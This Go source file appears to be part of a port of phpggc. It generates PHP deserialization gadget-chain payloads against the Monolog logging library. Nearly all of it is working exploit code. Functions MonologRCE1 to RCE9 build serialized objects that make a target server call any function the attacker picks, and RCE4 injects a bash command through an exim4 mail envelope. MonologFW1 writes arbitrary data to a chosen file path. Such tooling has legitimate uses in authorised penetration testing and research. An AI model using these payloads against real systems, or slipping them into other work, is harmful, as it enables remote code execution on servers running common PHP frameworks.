package php

import "time"

// This file ports the gadget chains in phpggc/gadgetchains/Monolog/.
// Each function returns bytes byte-identical to phpggc's CLI output for
// the same chain id and parameters. The Go signatures expose the same
// parameter set the upstream chain author published; see README.md for
// the chain catalog with version ranges and gadget vectors.

// monologProcessors builds the "current"+function processors array used
// by Monolog 2.x BufferHandler / GroupHandler chains (RCE/1/2/3/5/6).
func monologProcessors(function string) Node {
	return ArrayOf(
		Entry(Int(0), Str("current")),
		Entry(Int(1), Str(function)),
	)
}

// monologBufferEntry builds the inner record of a Monolog buffer:
// a:2:{i:0;<parameter>;s:5:"level";<level>;}. Used by every Monolog 2.x
// chain that lands its parameter inside a BufferHandler / FCH record.
// Level varies: Null for the canonical RCE1/2/3/5/6 path, Int(0) for the
// RCE7 self-referencing variant.
func monologBufferEntry(parameter string, level Node) Node {
	return ArrayOf(
		Entry(Int(0), Str(parameter)),
		Entry(Str("level"), level),
	)
}

// monolog2xBufferHandlerProps builds the 7-property body of a Monolog 2.x
// BufferHandler (handler, bufferSize, buffer, level, initialized,
// bufferLimit, processors). handlerValue is the nested handler node
// (often a reference back to the wrapping object) and bufferRecord is
// the buffer payload. processorsValue holds the [current, function]
// pair when this BufferHandler is the gadget-execution site.
func monolog2xBufferHandlerProps(handlerValue, bufferRecord, processorsValue Node) []Prop {
	return []Prop{
		Prot("handler", handlerValue),
		Prot("bufferSize", Int(-1)),
		Prot("buffer", bufferRecord),
		Prot("level", Null()),
		Prot("initialized", Bool(true)),
		Prot("bufferLimit", Int(-1)),
		Prot("processors", processorsValue),
	}
}

// MonologRCE1 builds the Monolog 1.4.1-1.6.0 / 1.17.2-2.7.0+ chain by
// cfreal: SyslogUdpHandler -> BufferHandler with a back-reference at
// r:2. Vector: __destruct. Calls function(parameter).
func MonologRCE1(function, parameter string) []byte {
	return monologSyslogUDPRCE(function, parameter, Prot("socket", nil))
}

// MonologRCE2 is RCE1's variant with a public $socket property (not
// protected). Same version range and vector; some forks of Monolog
// dropped the visibility modifier.
func MonologRCE2(function, parameter string) []byte {
	return monologSyslogUDPRCE(function, parameter, Pub("socket", nil))
}

// monologSyslogUDPRCE builds the shape shared by RCE1 / RCE2:
// SyslogUdpHandler whose $socket is a BufferHandler with a back-reference
// at r:2 and processors = [current, function]. socketProp.Name carries
// the visibility (protected for RCE1, public for RCE2); socketProp.Value
// is filled in by this helper with the inner BufferHandler.
func monologSyslogUDPRCE(function, parameter string, socketProp Prop) []byte {
	bufferHandler := Object("Monolog\\Handler\\BufferHandler", monolog2xBufferHandlerProps(
		Ref(2),
		ArrayOf(Entry(Int(0), monologBufferEntry(parameter, Null()))),
		monologProcessors(function),
	)...)
	socketProp.Value = bufferHandler

	return Dump(Object("Monolog\\Handler\\SyslogUdpHandler", socketProp))
}

// MonologRCE3 builds the Monolog 1.1.0-1.10.0 chain by theBumble:
// BufferHandler wrapping NativeMailerHandler. The mailer's processors
// hold [current, function]; the buffer record carries the parameter.
// Vector: __destruct.
func MonologRCE3(function, parameter string) []byte {
	mailer := Object(
		"Monolog\\Handler\\NativeMailerHandler",
		Prot("to", Null()),
		Prot("subject", Null()),
		Prot("headers", Null()),
		Prot("level", Null()),
		Prot("bubble", Bool(false)),
		Prot("formatter", Null()),
		Prot("processors", monologProcessors(function)),
	)

	return Dump(Object(
		"Monolog\\Handler\\BufferHandler",
		Prot("handler", mailer),
		Prot("bufferSize", Int(-1)),
		Prot("buffer", ArrayOf(Entry(Int(0), monologBufferEntry(parameter, Null())))),
		Prot("level", Null()),
		Prot("bubble", Bool(false)),
		Prot("formatter", Null()),
		Prot("processors", Null()),
	))
}

// MonologRCE4 builds the Monolog Command-injection chain by whira
// targeting Debian's exim4 MTA via mail() with extended-string syntax.
// Affected: ? <= 2.4.4+. Vector: __destruct. The command is wrapped in
// the exim4 `${run{/bin/bash -c "<cmd>"}{yes}{no}}` envelope as the
// chain requires.
func MonologRCE4(command string) []byte {
	exim4Payload := "${run{/bin/bash -c \"" + command + "\"}{yes}{no}}"

	mailer := Object(
		"Monolog\\Handler\\NativeMailerHandler",
		Prot("level", Int(1)),
		Prot("processors", ArrayOf(Entry(Int(0), Str("array_reverse")))),
		Prot("formatter", Object(
			"Monolog\\Formatter\\LineFormatter",
			Prot("format", Str("")),
		)),
		Prot("maxColumnWidth", Int(20)),
		Prot("parameters", ArrayOf(Entry(Int(0), Str("-be")))),
		Prot("to", ArrayOf(Entry(Int(0), Str("init@localhost")))),
		Prot("headers", ArrayOf(Entry(Int(0), Str(exim4Payload)))),
	)

	buffer := Object(
		"Monolog\\Handler\\BufferHandler",
		Prot("bufferSize", Int(2)),
		Prot("handler", mailer),
		Prot("buffer", ArrayOf(Entry(Int(0), ArrayOf(
			Entry(Str("level"), Int(100)),
			Entry(Str("message"), Int(1)),
			Entry(Str("context"), ArrayOf()),
			Entry(Str("extra"), ArrayOf()),
			Entry(Str("channel"), Int(1)),
		)))),
	)

	return Dump(Object(
		"Monolog\\Handler\\RollbarHandler",
		Priv("Monolog\\Handler\\RollbarHandler", "hasRecords", Bool(true)),
		Prot("rollbarLogger", buffer),
	))
}

// MonologRCE5 builds the Monolog 1.25-2.7.0+ chain by mayfly:
// FingersCrossedHandler wrapping GroupHandler whose single processor
// fires function(parameter). Vector: __destruct.
func MonologRCE5(function, parameter string) []byte {
	groupHandler := Object(
		"Monolog\\Handler\\GroupHandler",
		Prot("processors", monologProcessors(function)),
	)

	return Dump(Object(
		"Monolog\\Handler\\FingersCrossedHandler",
		Prot("passthruLevel", Int(0)),
		Prot("buffer", ArrayOf(Entry(Str("test"), monologBufferEntry(parameter, Null())))),
		Prot("handler", groupHandler),
	))
}

// MonologRCE6 builds the Monolog 1.10.0-2.7.0+ chain by mayfly:
// FingersCrossedHandler wrapping BufferHandler. Vector: __destruct.
// Among the most widely deployed Monolog chains, since Monolog 1.10 is
// a transitive dependency of most modern PHP frameworks.
func MonologRCE6(function, parameter string) []byte {
	bufferHandler := Object("Monolog\\Handler\\BufferHandler", monolog2xBufferHandlerProps(
		Null(),
		Null(),
		monologProcessors(function),
	)...)

	return Dump(Object(
		"Monolog\\Handler\\FingersCrossedHandler",
		Prot("passthruLevel", Int(0)),
		Prot("buffer", ArrayOf(Entry(Str("test"), monologBufferEntry(parameter, Null())))),
		Prot("handler", bufferHandler),
	))
}

// MonologRCE7 builds the Monolog 1.10.0-2.7.0+ chain by mir-hossein:
// self-referencing FingersCrossedHandler that abuses pos() (alias of
// current()) and stores its own "processors" array as an undeclared
// property. Vector: __destruct. The handler property is a back-reference
// to the outer FCH at r:1, avoiding the need for a second object.
func MonologRCE7(function, parameter string) []byte {
	return Dump(Object(
		"Monolog\\Handler\\FingersCrossedHandler",
		Prot("passthruLevel", Int(0)),
		Prot("handler", Ref(1)),
		Prot("buffer", ArrayOf(Entry(Int(0), monologBufferEntry(parameter, Int(0))))),
		Prot("processors", ArrayOf(
			Entry(Int(0), Str("pos")),
			Entry(Int(1), Str(function)),
		)),
	))
}

// MonologRCE8 builds the Monolog 3.0.0-3.1.0+ chain by Charles Fol +
// mir-hossein: GroupHandler -> BufferHandler -> LogRecord using PHP 8.1
// enums (E:...). The BufferHandler's processors run
// get_object_vars(end(...)) which surfaces the LogRecord's mixed
// property, then function(mixed). Vector: __destruct.
func MonologRCE8(function, parameter string) []byte {
	logRecord := Object(
		"Monolog\\LogRecord",
		Pub("level", Enum("Monolog\\Level", "Debug")),
		Pub("mixed", Str(parameter)),
	)

	bufferHandler := Object(
		"Monolog\\Handler\\BufferHandler",
		Prot("handler", Ref(3)),
		Prot("bufferSize", Int(1)),
		Prot("bufferLimit", Int(0)),
		Prot("buffer", ArrayOf(Entry(Int(0), logRecord))),
		Prot("initialized", Bool(true)),
		Prot("processors", ArrayOf(
			Entry(Int(0), Str("get_object_vars")),
			Entry(Int(1), Str("end")),
			Entry(Int(2), Str(function)),
		)),
	)

	return Dump(Object(
		"Monolog\\Handler\\GroupHandler",
		Prot("handlers", ArrayOf(Entry(Int(0), bufferHandler))),
	))
}

// MonologRCE9 builds the Monolog 3.0.0-3.1.0+ chain by mir-hossein:
// FingersCrossedHandler with passthruLevel as a Monolog\Level enum and
// a LogRecord whose "level" back-references the enum at r:2. The
// processors run get_object_vars(end(...)), surfacing the LogRecord's
// mixed property and feeding it to function. Vector: __destruct.
func MonologRCE9(function, parameter string) []byte {
	logRecord := Object(
		"Monolog\\LogRecord",
		Pub("level", Ref(2)),
		Pub("mixed", Str(parameter)),
	)

	return Dump(Object(
		"Monolog\\Handler\\FingersCrossedHandler",
		Prot("passthruLevel", Enum("Monolog\\Level", "Debug")),
		Prot("handler", Ref(1)),
		Prot("buffer", ArrayOf(Entry(Int(0), logRecord))),
		Prot("processors", ArrayOf(
			Entry(Int(0), Str("get_object_vars")),
			Entry(Int(1), Str("end")),
			Entry(Int(2), Str(function)),
		)),
	))
}

// MonologFW1 builds the Monolog 3.0.0-3.1.0+ FileWrite chain by
// mir-hossein: GroupHandler -> DeduplicationHandler whose
// deduplicationStore is the target path. The deduplicationLevel
// back-reference (r:8) triggers the write. data is the bytes to drop.
// when sets the LogRecord's datetime (use time.Now() in production;
// tests pin a frozen timestamp for byte-equality against testdata).
// Note: CR / LF in data are silently replaced with spaces, matching
// phpggc's preg_replace('/[\r\n]/', ' ', $data) shape.
//
// The DateTimeImmutable wire shape includes a microsecond-precision
// 'date' string and 'timezone' that defaults to UTC (the canonical form
// phpggc emits). when is normalised to UTC.
func MonologFW1(remotePath, data string, when time.Time) []byte {
	cleaned := monologStripCRLF(data)
	dateStr := when.UTC().Format("2006-01-02 15:04:05.000000")

	datetime := Object(
		"DateTimeImmutable",
		Pub("date", Str(dateStr)),
		Pub("timezone_type", Int(3)),
		Pub("timezone", Str("UTC")),
	)

	logRecord := Object(
		"Monolog\\LogRecord",
		Pub("level", Enum("Monolog\\Level", "Debug")),
		Pub("message", Str(cleaned)),
		Pub("datetime", datetime),
	)

	deduplication := Object(
		"Monolog\\Handler\\DeduplicationHandler",
		Prot("deduplicationStore", Str(remotePath)),
		Prot("bufferSize", Int(1)),
		Prot("buffer", ArrayOf(Entry(Int(0), logRecord))),
		Prot("deduplicationLevel", Ref(8)),
	)

	return Dump(Object(
		"Monolog\\Handler\\GroupHandler",
		Prot("handlers", ArrayOf(Entry(Int(0), deduplication))),
	))
}

// monologStripCRLF mirrors phpggc's preg_replace('/[\r\n]/', ' ', $data)
// applied to the FW1 data parameter so CR / LF bytes do not break the
// deduplication store's line-oriented format.
func monologStripCRLF(s string) string {
	b := []byte(s)
	for i, c := range b {
		if c == '\r' || c == '\n' {
			b[i] = ' '
		}
	}

	return string(b)
}
